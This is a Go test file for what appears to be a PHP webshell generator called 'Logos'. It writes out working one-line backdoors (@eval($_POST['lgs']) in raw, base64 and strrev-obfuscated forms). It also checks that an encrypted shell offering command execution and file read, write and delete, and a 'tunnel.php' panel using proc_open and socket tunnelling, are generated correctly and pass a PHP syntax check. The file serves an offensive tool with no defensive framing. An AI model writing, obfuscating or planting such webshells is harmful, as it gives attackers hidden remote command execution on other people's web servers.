package generator

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"os/exec"
	"regexp"
	"strings"
	"testing"

	"logos/internal/model"
)

func mustGenerate(t *testing.T, req model.GenRequest) model.GenResult {
	t.Helper()
	res, err := Generate(req)
	if err != nil {
		t.Fatalf("Generate(%+v) error: %v", req, err)
	}
	return res
}

func checkResultMeta(t *testing.T, res model.GenResult, wantKind, wantFile string) {
	t.Helper()
	if res.Lang != "php" {
		t.Errorf("Lang = %q, want php", res.Lang)
	}
	if res.Kind != wantKind {
		t.Errorf("Kind = %q, want %q", res.Kind, wantKind)
	}
	if res.Filename != wantFile {
		t.Errorf("Filename = %q, want %q", res.Filename, wantFile)
	}
	if res.Size != len(res.Code) {
		t.Errorf("Size = %d, len(Code) = %d", res.Size, len(res.Code))
	}
	sum := sha256.Sum256([]byte(res.Code))
	if res.SHA256 != hex.EncodeToString(sum[:]) {
		t.Errorf("SHA256 mismatch: got %s", res.SHA256)
	}
}

func TestGenerateMiniEncodings(t *testing.T) {
	cases := []struct {
		encode   string
		filename string
		contains string
		absent   string
	}{
		{"raw", "shell.php", "@eval($_POST['lgs']);", "base64_decode"},
		{"base64", "shell_b64.php", "@eval(base64_decode($_POST['lgs']));", "strrev"},
		{"obf", "shell_obf.php", "@eval(base64_decode(strrev($_POST['lgs'])));", ""},
	}
	for _, tc := range cases {
		t.Run(tc.encode, func(t *testing.T) {
			res := mustGenerate(t, model.GenRequest{Lang: "php", Kind: "mini", Param: "lgs", Encode: tc.encode})
			checkResultMeta(t, res, "mini", tc.filename)
			if !strings.HasPrefix(res.Code, "<?php") {
				t.Errorf("code should start with <?php: %q", res.Code)
			}
			if !strings.Contains(res.Code, tc.contains) {
				t.Errorf("code missing %q:\n%s", tc.contains, res.Code)
			}
			if tc.absent != "" && strings.Contains(res.Code, tc.absent) {
				t.Errorf("code should not contain %q:\n%s", tc.absent, res.Code)
			}
			if len(res.Warnings) != 0 {
				t.Errorf("unexpected warnings: %v", res.Warnings)
			}
		})
	}
}

func TestGenerateMiniDefaultsAndCustomParam(t *testing.T) {
	res := mustGenerate(t, model.GenRequest{})
	checkResultMeta(t, res, "mini", "shell.php")
	if !strings.Contains(res.Code, "@eval($_POST['lgs']);") {
		t.Errorf("empty req should default to mini/raw/lgs, got:\n%s", res.Code)
	}

	res = mustGenerate(t, model.GenRequest{Kind: "mini", Encode: "base64", Param: "cmd_1"})
	if !strings.Contains(res.Code, "base64_decode($_POST['cmd_1'])") {
		t.Errorf("custom param not embedded:\n%s", res.Code)
	}
	if strings.Contains(res.Code, "'lgs'") {
		t.Errorf("custom param should replace default:\n%s", res.Code)
	}
}

func TestGenerateMiniCommentsAndMinify(t *testing.T) {
	commentRe := regexp.MustCompile(`/\* [0-9a-f]{6} \*/`)
	strictRe := regexp.MustCompile(`^<\?php\n/\* [0-9a-f]{6} \*/\n@eval\(\$_POST\['lgs'\]\);\n$`)
	res := mustGenerate(t, model.GenRequest{Kind: "mini", Encode: "raw", Comments: true})
	if !strictRe.MatchString(res.Code) {
		t.Errorf("comments format mismatch: %q", res.Code)
	}
	if !commentRe.MatchString(res.Code) {
		t.Errorf("missing 6-hex comment in %q", res.Code)
	}

	res = mustGenerate(t, model.GenRequest{Kind: "mini", Encode: "raw", Minify: true})
	if strings.Contains(res.Code, "\n") {
		t.Errorf("minified code must not contain newlines: %q", res.Code)
	}
	if res.Code != "<?php @eval($_POST['lgs']);" {
		t.Errorf("minified raw = %q", res.Code)
	}

	res = mustGenerate(t, model.GenRequest{Kind: "mini", Encode: "obf", Comments: true, Minify: true})
	if strings.Contains(res.Code, "\n") {
		t.Errorf("minified code must not contain newlines: %q", res.Code)
	}
	minRe := regexp.MustCompile(`^<\?php /\* [0-9a-f]{6} \*/ @eval\(base64_decode\(strrev\(\$_POST\['lgs'\]\)\)\);$`)
	if !minRe.MatchString(res.Code) {
		t.Errorf("minified comments format mismatch: %q", res.Code)
	}
}

func TestGenerateParamValidation(t *testing.T) {
	bad := []string{"1abc", "a-b", "a b", "a.b", "中文", strings.Repeat("a", 34)}
	for _, p := range bad {
		if _, err := Generate(model.GenRequest{Kind: "mini", Param: p}); err == nil {
			t.Errorf("param %q expected error, got nil", p)
		}
	}
	good := []string{"_", "lgs", "a1_B2", strings.Repeat("a", 33)}
	for _, p := range good {
		if _, err := Generate(model.GenRequest{Kind: "mini", Param: p}); err != nil {
			t.Errorf("param %q unexpected error: %v", p, err)
		}
	}
}

func TestGenerateRejectsUnsupported(t *testing.T) {
	for _, lang := range []string{"jsp", "aspx", "JSP"} {
		_, err := Generate(model.GenRequest{Lang: lang, Kind: "mini"})
		if err == nil || !strings.Contains(err.Error(), "后续版本") {
			t.Errorf("lang %q error = %v, want 后续版本 message", lang, err)
		}
	}
	if _, err := Generate(model.GenRequest{Lang: "python"}); err == nil {
		t.Error("unknown lang should error")
	}
	if _, err := Generate(model.GenRequest{Kind: "unknown"}); err == nil {
		t.Error("unknown kind should error")
	}
	if _, err := Generate(model.GenRequest{Kind: "mini", Encode: "rot13"}); err == nil {
		t.Error("unknown mini encode should error")
	}
}

func TestGenerateLogos(t *testing.T) {
	pw := "Logos_2026_9f2c"
	res := mustGenerate(t, model.GenRequest{Lang: "php", Kind: "logos", Password: pw, Comments: true})
	checkResultMeta(t, res, "logos", "logos.php")
	if len(res.Warnings) != 0 {
		t.Errorf("unexpected warnings: %v", res.Warnings)
	}
	checks := []string{
		"<?php",
		"hash('sha256', '" + pw + "' . '/logos/v1', true)",
		"aes-256-gcm",
		"openssl_decrypt(",
		"openssl_encrypt(",
		"php://input",
		"'exec'", "'list'", "'read'", "'write'", "'delete'", "'mkdir'", "'rename'",
		"base64_encode($__logos_nonce . $__logos_rct . $__logos_rtag)",
		"JSON_INVALID_UTF8_SUBSTITUTE",
		"/* Logos Shell",
	}
	for _, w := range checks {
		if !strings.Contains(res.Code, w) {
			t.Errorf("logos code missing %q", w)
		}
	}
	if strings.Contains(res.Code, "__LOGOS_PASSWORD__") || strings.Contains(res.Code, "__LOGOS_HEADER__") {
		t.Error("logos code contains unreplaced placeholder")
	}
	if strings.Contains(res.Code, "str_contains") || strings.Contains(res.Code, "fn(") || strings.Contains(res.Code, "??") {
		t.Error("logos code must stay PHP 7.3 compatible")
	}

	// Comments off
	res2 := mustGenerate(t, model.GenRequest{Kind: "logos", Password: pw})
	if strings.Contains(res2.Code, "/* Logos Shell") {
		t.Error("comments=false should not include header comment")
	}
	if !strings.Contains(res2.Code, "hash('sha256', '"+pw+"' . '/logos/v1', true)") {
		t.Error("missing key derivation")
	}

	// Minify keeps strings intact and removes newlines
	res3 := mustGenerate(t, model.GenRequest{Kind: "logos", Password: pw, Comments: true, Minify: true})
	if strings.Contains(res3.Code, "\n") {
		t.Errorf("minified logos should have no newlines")
	}
	if !strings.Contains(res3.Code, "hash('sha256', '"+pw+"' . '/logos/v1', true)") {
		t.Error("minified logos broke key derivation string")
	}
	if !strings.Contains(res3.Code, "/* Logos Shell") {
		t.Error("minified logos should preserve header comment")
	}
	if !strings.Contains(res3.Code, "rtrim($__logos_p, '/\\\\')") {
		t.Errorf("minified logos broke backslash string literal")
	}
}

func TestGenerateLogosPasswordRules(t *testing.T) {
	if _, err := Generate(model.GenRequest{Kind: "logos"}); err == nil {
		t.Error("empty password should error")
	}
	if _, err := Generate(model.GenRequest{Kind: "logos", Password: "12345"}); err == nil {
		t.Error("<6 password should error")
	}
	if _, err := Generate(model.GenRequest{Kind: "logos", Password: "12345六"}); err != nil {
		t.Errorf("6-rune password should be accepted: %v", err)
	}
	res := mustGenerate(t, model.GenRequest{Kind: "logos", Password: "123456"})
	if len(res.Warnings) == 0 || !strings.Contains(res.Warnings[0], "8") {
		t.Errorf("short password should warn about 8+ chars, got %v", res.Warnings)
	}
	res = mustGenerate(t, model.GenRequest{Kind: "logos", Password: "12345678"})
	if len(res.Warnings) != 0 {
		t.Errorf("8-char password should not warn, got %v", res.Warnings)
	}

	// Single-quote escaping for backslash and quote.
	res = mustGenerate(t, model.GenRequest{Kind: "logos", Password: `ab'cd\efgh`})
	want := `hash('sha256', 'ab\'cd\\efgh' . '/logos/v1', true)`
	if !strings.Contains(res.Code, want) {
		t.Errorf("password escaping wrong, want substring %s", want)
	}
}

func TestGenerateFull(t *testing.T) {
	res := mustGenerate(t, model.GenRequest{Lang: "php", Kind: "full", Comments: true})
	checkResultMeta(t, res, "full", "tunnel.php")
	if len(res.Warnings) == 0 || !strings.Contains(strings.Join(res.Warnings, " "), "change-me") {
		t.Errorf("default full password should warn about change-me, got %v", res.Warnings)
	}
	for _, w := range []string{"session_start()", "hash_equals(", "$__pw = 'change-me'", "=== 'cmd'", "=== 'ls'", "=== 'get'", "=== 'put'", "=== 'tunnel'", "$_SESSION", "proc_open", "stream_socket_client"} {
		if !strings.Contains(res.Code, w) {
			t.Errorf("full code missing %q", w)
		}
	}

	res2 := mustGenerate(t, model.GenRequest{Kind: "full", Password: "Str0ng_Panel_Pass"})
	if strings.Contains(res2.Code, "$__pw = 'change-me'") {
		t.Error("custom password should not assign change-me")
	}
	if len(res2.Warnings) != 0 {
		t.Errorf("strong custom password should have no warnings, got %v", res2.Warnings)
	}
	if !strings.Contains(res2.Code, "$__pw = 'Str0ng_Panel_Pass'") {
		t.Error("custom password not embedded")
	}

	res3 := mustGenerate(t, model.GenRequest{Kind: "full", Password: `a'b\c`})
	if !strings.Contains(res3.Code, `$__pw = 'a\'b\\c'`) {
		t.Errorf("full password escaping wrong")
	}
}

func TestMinifyPHP(t *testing.T) {
	src := "<?php\n$a = 'hello  world';\n$b = \"line1\\nline2 \\\" q\";\n/* keep  me */\necho $a . $b;\n"
	got := minifyPHP(src)
	if strings.Contains(got, "\n") {
		t.Errorf("minified output contains newline: %q", got)
	}
	for _, want := range []string{"'hello  world'", `"line1\nline2 \" q"`, "/* keep  me */", "echo $a . $b;"} {
		if !strings.Contains(got, want) {
			t.Errorf("minified output lost %q: %s", want, got)
		}
	}
}

// TestObfEncodingMatchesClient verifies the obf transform used by the payload
// client (reverse(base64(code))) is exactly what the generated obf shell
// reverses and decodes back to the original code.
func TestObfEncodingMatchesClient(t *testing.T) {
	code := `$r=array('ok'=>true,'out'=>'hi');echo base64_encode('x');`
	wire := reverse(base64.StdEncoding.EncodeToString([]byte(code)))
	// PHP template performs: base64_decode(strrev($_POST['lgs']))
	inner := reverse(wire)
	decoded, err := base64.StdEncoding.DecodeString(inner)
	if err != nil {
		t.Fatalf("decode failed: %v", err)
	}
	if string(decoded) != code {
		t.Fatalf("decoded = %q, want %q", decoded, code)
	}
	res := mustGenerate(t, model.GenRequest{Kind: "mini", Encode: "obf"})
	if !strings.Contains(res.Code, "base64_decode(strrev($_POST['lgs']))") {
		t.Fatalf("obf template does not match client encoding: %s", res.Code)
	}
	// base64 variant performs: base64_decode($_POST['lgs'])
	resB64 := mustGenerate(t, model.GenRequest{Kind: "mini", Encode: "base64"})
	if !strings.Contains(resB64.Code, "base64_decode($_POST['lgs'])") {
		t.Fatalf("base64 template mismatch: %s", resB64.Code)
	}
	// raw variant evaluates the value directly.
	resRaw := mustGenerate(t, model.GenRequest{Kind: "mini", Encode: "raw"})
	if !strings.Contains(resRaw.Code, "@eval($_POST['lgs'])") {
		t.Fatalf("raw template mismatch: %s", resRaw.Code)
	}
}

func reverse(s string) string {
	b := []byte(s)
	for i, j := 0, len(b)-1; i < j; i, j = i+1, j-1 {
		b[i], b[j] = b[j], b[i]
	}
	return string(b)
}

// TestGeneratedPHPSyntax runs `php -l` (via stdin, no temp files) over every
// generated template when PHP is available. Skipped when php is missing.
func TestGeneratedPHPSyntax(t *testing.T) {
	php, err := exec.LookPath("php")
	if err != nil {
		t.Skip("未找到 php，跳过 PHP 语法检查")
	}
	reqs := []model.GenRequest{
		{Kind: "mini", Encode: "raw"},
		{Kind: "mini", Encode: "raw", Comments: true, Minify: true},
		{Kind: "mini", Encode: "base64"},
		{Kind: "mini", Encode: "obf", Comments: true},
		{Kind: "mini", Encode: "obf", Minify: true},
		{Kind: "logos", Password: "Logos_2026_9f2c"},
		{Kind: "logos", Password: "Logos_2026_9f2c", Comments: true},
		{Kind: "logos", Password: "Logos_2026_9f2c", Comments: true, Minify: true},
		{Kind: "logos", Password: `p'w\rd1234`, Minify: true},
		{Kind: "full"},
		{Kind: "full", Password: "Str0ng_Panel_Pass", Comments: true},
		{Kind: "full", Password: `a'b\c'defgh`},
	}
	for i, req := range reqs {
		res, err := Generate(req)
		if err != nil {
			t.Fatalf("req[%d] Generate: %v", i, err)
		}
		cmd := exec.Command(php, "-l")
		cmd.Stdin = strings.NewReader(res.Code)
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Errorf("req[%d] %+v php -l failed: %v\n%s", i, req, err, out)
		}
	}
}
